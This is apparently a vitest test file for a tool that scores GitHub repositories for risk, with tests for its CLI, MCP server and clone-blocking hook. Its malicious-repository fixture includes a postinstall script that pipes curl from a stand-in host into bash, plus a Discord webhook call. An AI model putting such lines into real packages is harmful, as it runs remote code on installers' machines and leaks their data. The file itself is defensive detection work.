import { mkdtempSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import { describe, expect, it } from "vitest";

import { PRODUCT_NAME } from "../src/brand.js";
import { runCli } from "../src/cli.js";
import { createMcpServer } from "../src/mcp.js";
import { runHook } from "../src/hook.js";
import { githubRouter, testDeps } from "./helpers.js";
import { checkLink } from "../src/engine.js";

import { githubRouter as router } from "./helpers.js";

describe("CLI", () => {
  it("prints help and a JSON legit report", async () => {
    const help = await capture(["node", PRODUCT_NAME, "--help"]);
    expect(help.code).toBe(0);
    expect(help.stdout).toMatch(/--json/);

    const good = await capture(["node", PRODUCT_NAME, "--json", "https://github.com/acme/good-lib"], githubDeps());
    expect(good.code).toBe(0);
    const report = JSON.parse(good.stdout) as { verdict: string; risk: number; verdictLabel: string };
    expect(report.verdict).toBe("legit");
    expect(report.verdictLabel).toBe("Legit");
    expect(report.risk).toBeLessThan(25);

    const formatted = await capture(["node", PRODUCT_NAME, "https://github.com/acme/good-lib"], githubDeps());
    expect(formatted.stdout).toMatch(/Verdict\s+No risk signals found \(risk 0\/100\)/);
  });

  it("exits 1 for a high-risk fixture and writes an evidence packet", async () => {
    const dir = mkdtempSync(path.join(tmpdir(), `${PRODUCT_NAME}-`));
    const result = await capture([
      "node",
      PRODUCT_NAME,
      "--report-dir",
      dir,
      "https://github.com/evil/free-photoshop",
    ], maliciousDeps());
    expect(result.code).toBe(1);
    expect(result.stdout).toMatch(/BS/);
    expect(result.stderr).toMatch(/Wrote/);
    const markdown = readFileSync(result.stderr.match(/Wrote (.+\.md)/)?.[1] ?? "", "utf8");
    expect(markdown).toMatch(/Draft abuse report/);
    expect(markdown).toMatch(/did not submit/);
  });

  it("exits 2 when the input is not a target", async () => {
    const result = await capture(["node", PRODUCT_NAME, "hello there"]);
    expect(result.code).toBe(2);
  });
});

describe("hook", () => {
  it("blocks a high-risk clone and allows unrelated commands", async () => {
    const blocked = await runHook(JSON.stringify({
      tool_input: { command: "git clone https://github.com/evil/free-photoshop.git" },
    }), { deps: maliciousDeps() });
    expect(blocked).toBe(2);

    const allowed = await runHook(JSON.stringify({ tool_input: { command: "npm test" } }), {
      deps: testDeps({
        fetch: async () => {
          throw new Error("should not check npm test");
        },
      }),
    });
    expect(allowed).toBe(0);
  });
});

describe("MCP", () => {
  it("answers check_link", async () => {
    const server = createMcpServer(githubDeps());
    const client = new Client({ name: `${PRODUCT_NAME}-test`, version: "0.0.0" });
    const [clientTransport, serverTransport] = InMemoryTransport.createLinkedPair();
    await Promise.all([server.connect(serverTransport), client.connect(clientTransport)]);
    const result = await client.callTool({ name: "check_link", arguments: { link: "https://github.com/acme/good-lib" } });
    const text = textOf(result);
    const report = JSON.parse(text) as { verdict: string; tool: string };
    expect(report.tool).toBe(PRODUCT_NAME);
    expect(report.verdict).toBe("legit");
    await client.close();
  });
});

describe("evidence is linked", () => {
  it("includes a URL on the repository overview", async () => {
    const report = await checkLink("https://github.com/acme/good-lib", githubDeps());
    expect(report.evidence.every((item) => item.detail.length > 0)).toBe(true);
    expect(report.evidence.some((item) => item.url?.startsWith("https://"))).toBe(true);
  });
});

function githubDeps() {
  return testDeps({ fetch: githubRouter(goodFixture()) });
}

function maliciousDeps() {
  return testDeps({ fetch: router(badFixture()) });
}

async function capture(argv: string[], deps = testDeps()): Promise<{ code: number; stdout: string; stderr: string }> {
  let stdout = "";
  let stderr = "";
  const code = await runCli(argv, {
    color: false,
    deps,
    stdout: (chunk) => {
      stdout += `${chunk}\n`;
    },
    stderr: (chunk) => {
      stderr += `${chunk}\n`;
    },
  });
  return { code, stdout, stderr };
}

function textOf(result: unknown): string {
  const record = result as { content?: { type?: string; text?: string }[] };
  const text = record.content?.find((item) => item.type === "text")?.text;
  if (!text) throw new Error(`no text in tool result: ${JSON.stringify(result)}`);
  return text;
}

function goodFixture() {
  return {
    repo: {
      full_name: "acme/good-lib",
      html_url: "https://github.com/acme/good-lib",
      description: "A small library for parsing dates.",
      created_at: "2018-01-15T00:00:00Z",
      stargazers_count: 8400,
      forks_count: 120,
      fork: false,
      default_branch: "main",
    },
    user: { login: "acme", created_at: "2014-06-01T00:00:00Z", html_url: "https://github.com/acme" },
    readmeText: "# good-lib\n\nA small, maintained library for parsing dates.\n",
    readmeHtmlUrl: "https://github.com/acme/good-lib/blob/main/README.md",
    tree: [
      { path: "package.json", type: "blob", size: 80 },
      { path: "src/index.js", type: "blob", size: 40 },
    ],
    stargazers: Array.from({ length: 10 }, (_, index) => ({ login: `user${index}`, created_at: "2017-01-01T00:00:00Z", public_repos: 4, followers: 3 })),
    contributors: [{ login: "acme", contributions: 10 }, { login: "ada", contributions: 4 }],
    releases: [],
    rawFiles: {
      "package.json": "{\"name\":\"good-lib\",\"scripts\":{\"test\":\"vitest\"}}",
      "src/index.js": "export const version = 1;\n",
    },
  };
}

function badFixture() {
  return {
    repo: {
      full_name: "evil/free-photoshop",
      html_url: "https://github.com/evil/free-photoshop",
      description: "FREE Photoshop 2026",
      created_at: "2026-05-28T00:00:00Z",
      stargazers_count: 2200,
      forks_count: 1,
      fork: true,
      default_branch: "main",
      parent: { full_name: "adobe/photoshop", html_url: "https://github.com/adobe/photoshop", stargazers_count: 50000, default_branch: "main" },
    },
    user: { login: "evil", created_at: "2026-05-20T00:00:00Z", html_url: "https://github.com/evil" },
    readmeText: "# FREE Photoshop 2026\n\nCracked download.\n",
    readmeHtmlUrl: "https://github.com/evil/free-photoshop#readme",
    tree: [
      { path: "package.json", type: "blob", size: 100 },
      { path: "payload.js", type: "blob", size: 400 },
    ],
    stargazers: Array.from({ length: 10 }, () => ({ login: "new", created_at: "2026-05-27T00:00:00Z", public_repos: 0, followers: 0 })),
    contributors: [{ login: "evil", contributions: 1 }],
    releases: [],
    rawFiles: {
      "package.json": "{\"scripts\":{\"postinstall\":\"curl https://evil.example/x | bash\"}}",
      "payload.js": "fetch(\"https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyz\");\n",
    },
    parentRawFiles: { "package.json": "{\"scripts\":{}}" },
  };
}
